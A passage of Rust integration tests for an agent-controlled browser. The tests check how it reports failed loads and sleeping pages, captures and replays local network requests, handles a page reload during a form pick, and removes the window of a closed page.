    assert_eq!(r.err().as_deref(), Some("nav_failed"), "{}", a.last_error);
    assert_eq!(
        a.last_error["message"],
        "the page didn't load: the name `purowser-test.invalid` didn't resolve (no such site, or no network)"
    );
    let r = a.call_raw("page.open", json!({"url": "http://refuses.test/"}));
    assert_eq!(r.err().as_deref(), Some("nav_failed"), "{}", a.last_error);
    assert_eq!(
        a.last_error["message"],
        "the page didn't load: `refuses.test` refused the connection"
    );
    // And not asked for a second time: the network layer's own tries (six or seven) are all the site saw.
    let tunnels = a.ok("net.list", json!({"url": "refuses.test:80"}))["exchanges"]
        .as_array()
        .unwrap()
        .len();
    assert!(
        (1..=9).contains(&tunnels),
        "{tunnels} tunnels asked of a site that refuses"
    );
    // A page whose server went away: a reload says so, and the page keeps what it showed.
    let gone = a.ok("page.open", json!({"url": fx.url("/dies?n=reload")}))["page"].clone();
    let r = a.call_raw("page.reload", json!({"page": gone}));
    assert_eq!(r.err().as_deref(), Some("nav_failed"), "{}", a.last_error);
    let text = a.ok("tree.read", json!({"page": gone}))["text"].clone();
    assert!(
        text.as_str().unwrap().contains("Here while its server was"),
        "{text}"
    );
    // Asleep, it can't come back: the call that wakes it says so instead of reading an empty page; a call that
    // takes it elsewhere goes through.
    let napper = a.ok(
        "page.open",
        json!({"url": fx.url("/dies?n=nap"), "sleep_after": 1}),
    )["page"]
        .clone();
    until_asleep(&mut a, &napper, Duration::from_secs(10));
    let r = a.call_raw("tree.read", json!({"page": napper}));
    assert_eq!(r.err().as_deref(), Some("nav_failed"), "{}", a.last_error);
    assert!(
        a.last_error["message"]
            .as_str()
            .unwrap_or_default()
            .starts_with("the page was asleep and didn't load again: "),
        "{}",
        a.last_error
    );
    // It sleeps on as it was, its address kept: the next call tries again (and fails again here).
    assert!(asleep(&mut a, &napper), "back to sleep after a failed wake");
    let listed = a.ok("page.list", json!({}));
    assert!(listed.to_string().contains("/dies?n=nap"), "{listed}");
    let r = a.call_raw("tree.read", json!({"page": napper}));
    assert_eq!(r.err().as_deref(), Some("nav_failed"), "{}", a.last_error);
    let nav = a.ok(
        "page.navigate",
        json!({"page": napper, "url": fx.url("/page?title=Elsewhere")}),
    );
    assert_eq!(nav["readiness"]["ready"], true, "{nav}");
    // page.awake on one that can't come back says so too.
    let second = a.ok(
        "page.open",
        json!({"url": fx.url("/dies?n=awake"), "sleep_after": 1}),
    )["page"]
        .clone();
    until_asleep(&mut a, &second, Duration::from_secs(10));
    let r = a.call_raw("page.awake", json!({"page": second}));
    assert_eq!(r.err().as_deref(), Some("nav_failed"), "{}", a.last_error);
    assert!(
        asleep(&mut a, &second),
        "back to sleep after a failed page.awake"
    );
    // A page that is a file to download: that is what came, not a failure, and it is asked for once.
    a.ok("page.open", json!({"url": fx.url("/download")}));
    std::thread::sleep(Duration::from_millis(500));
    assert_eq!(fx.requests_matching("/download").len(), 1);
    app.quit();
}

/// IT-401 (D-47): a page on this Mac's own address (a local development server; `127.0.0.1`, `localhost`, `[::1]`):
/// the engine goes there past the proxy, so its requests are read from inside the browser once the page is watched, as a tunnelled site's are.
#[test]
#[ignore]
fn it401_a_local_pages_requests_are_read_from_inside() {
    use serde_json::json;
    let fx = Fixtures::start();
    let profile = tempfile::tempdir().unwrap();
    std::fs::write(profile.path().join("network-contents"), b"").unwrap();
    let mut app = App::launch_in(profile, &["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "local"}));
    let fx6 = Fixtures::start_ipv6();
    let pings = |fx: &Fixtures| {
        fx.net_requests()
            .iter()
            .filter(|l| l.starts_with("GET /net/api/ping"))
            .count()
    };
    for (server, host) in [(&fx, "127.0.0.1"), (&fx, "localhost"), (&fx6, "[::1]")] {
        let before = pings(server);
        let url = server.url("/page?title=Local").replace("127.0.0.1", host);
        let p = a.ok("page.open", json!({"url": url}))["page"].clone();
        let w = a.ok("net.watch", json!({"page": p}));
        assert_eq!(w["watching"], true, "{w}");
        let tab: u64 = p
            .as_str()
            .unwrap()
            .rsplit('.')
            .next()
            .unwrap()
            .parse()
            .unwrap();
        app.call(Command::Eval {
            tab: Some(tab),
            js: format!("fetch('/net/api/ping?local={host}'); 'ok'"),
        });
        let t = Instant::now();
        let found = loop {
            let list = a.ok("net.list", json!({"page": p}));
            if let Some(e) = list["exchanges"].as_array().unwrap().iter().find(|e| {
                e["url"]
                    .as_str()
                    .is_some_and(|u| u.contains(&format!("/net/api/ping?local={host}")))
            }) {
                break e.clone();
            }
            assert!(t.elapsed() < Duration::from_secs(5), "never listed: {list}");
            std::thread::sleep(Duration::from_millis(100));
        };
        assert_eq!(found["status"], 200, "{found}");
        // Once: neither the proxy nor the engine lists it twice.
        std::thread::sleep(Duration::from_millis(500));
        let listed = a.ok("net.list", json!({"page": p}))["exchanges"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|e| {
                e["url"]
                    .as_str()
                    .is_some_and(|u| u.contains(&format!("/net/api/ping?local={host}")))
            })
            .count();
        assert_eq!(listed, 1, "{host}");
        assert_eq!(
            pings(server) - before,
            1,
            "{host}: the request went out once"
        );
    }
    // A replay leaves the captured languages to the loader (which writes the same), and sends a changed one as set.
    a.ok("net.config", json!({"bodies": true}));
    let p = a.ok("page.open", json!({"url": fx.url("/page?title=Lang")}))["page"].clone();
    a.ok("net.watch", json!({"page": p}));
    let tab: u64 = p
        .as_str()
        .unwrap()
        .rsplit('.')
        .next()
        .unwrap()
        .parse()
        .unwrap();
    app.call(Command::Eval {
        tab: Some(tab),
        js: "fetch('/net/api/lang'); 'ok'".into(),
    });
    let t = Instant::now();
    let (id, asked) = loop {
        let list = a.ok("net.list", json!({"page": p}));
        if let Some(e) = list["exchanges"].as_array().unwrap().iter().find(|e| {
            e["url"]
                .as_str()
                .is_some_and(|u| u.contains("/net/api/lang"))
                && e["status"] == 200
        }) {
            let got = a.ok("net.get", json!({"id": e["id"]}));
            let text = got["response_body"]["text"]
                .as_str()
                .unwrap_or_default()
                .to_string();
            break (
                e["id"].clone(),
                text.rsplit("al=").next().unwrap_or_default().to_string(),
            );
        }
        assert!(t.elapsed() < Duration::from_secs(5), "never listed: {list}");
        std::thread::sleep(Duration::from_millis(100));
    };
    assert!(
        asked != "-" && !asked.is_empty(),
        "the page's request asked for languages: {asked}"
    );
    let plain = a.ok("net.replay", json!({"id": id}));
    let echoed = plain["response_body"]["text"].as_str().unwrap_or_default();
    assert!(echoed.ends_with(&format!("al={asked}")), "{echoed}");
    let changed = a.ok(
        "net.replay",
        json!({"id": id, "modify": {"set_headers": [{"name": "Accept-Language", "value": "fr-FR"}]}}),
    );
    let echoed = changed["response_body"]["text"]
        .as_str()
        .unwrap_or_default();
    assert!(echoed.ends_with("al=fr-FR"), "{echoed}");
    app.quit();
}

/// IT-403: a pick whose `change` takes the page to another document, then the next pick, ten times. WebKit never
/// answers a question sent as the page leaves its document (about one pick in four was asked so): the call is asked
/// again of the new document and the pick counts as taken, never a 15 s wait.
#[test]
#[ignore]
fn it403_a_pick_that_reloads_the_page_never_stalls() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1"}));
    for i in 0..10 {
        let k = a.ok("page.open", json!({"url": fx.url("/reload-pick")}))["page"].clone();
        let t = Instant::now();
        let r = a.ok(
            "script.run",
            json!({"source": "const p = browser.page(args.page); const y = await p.find('combobox', 'Year'); \
                const k = await p.find('combobox', 'Kind'); await p.select(y, '2027'); await p.waitForSelector('#year'); \
                await p.select(k, 'All'); result(await p.read());", "args": {"page": k}}),
        );
        let took = t.elapsed();
        assert!(
            r["result"]
                .as_str()
                .unwrap_or_default()
                .contains("year 2027 kind All"),
            "{i}: {r}"
        );
        assert!(took < Duration::from_secs(8), "{i}: took {took:?}");
        a.ok("page.close", json!({"page": k}));
    }
    app.quit();
}

/// IT-413: a parked page's stage (a transparent window of its own behind the user's) goes as soon as its page
/// leaves it, not when another page is parked next.
#[test]
#[ignore]
fn it413_an_emptied_stage_goes_at_once() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "it413"}));
    let windows = |app: &mut App| {
        app.call(Command::VisibleWindows)
            .as_array()
            .map_or(0, Vec::len)
    };
    let first = a.ok("page.open", json!({"url": fx.url("/page?title=One")}))["page"].clone();
    a.ok("page.open", json!({"url": fx.url("/page?title=Two")}));
    let with_two = windows(&mut app);
    a.ok("page.close", json!({"page": first}));
    let start = Instant::now();
    let mut now = windows(&mut app);
    while now >= with_two && start.elapsed() < Duration::from_secs(3) {
        std::thread::sleep(Duration::from_millis(100));
        now = windows(&mut app);
    }
    assert_eq!(
        now,
        with_two - 1,
        "the closed page's stage is still on screen"
    );
    app.quit();
}
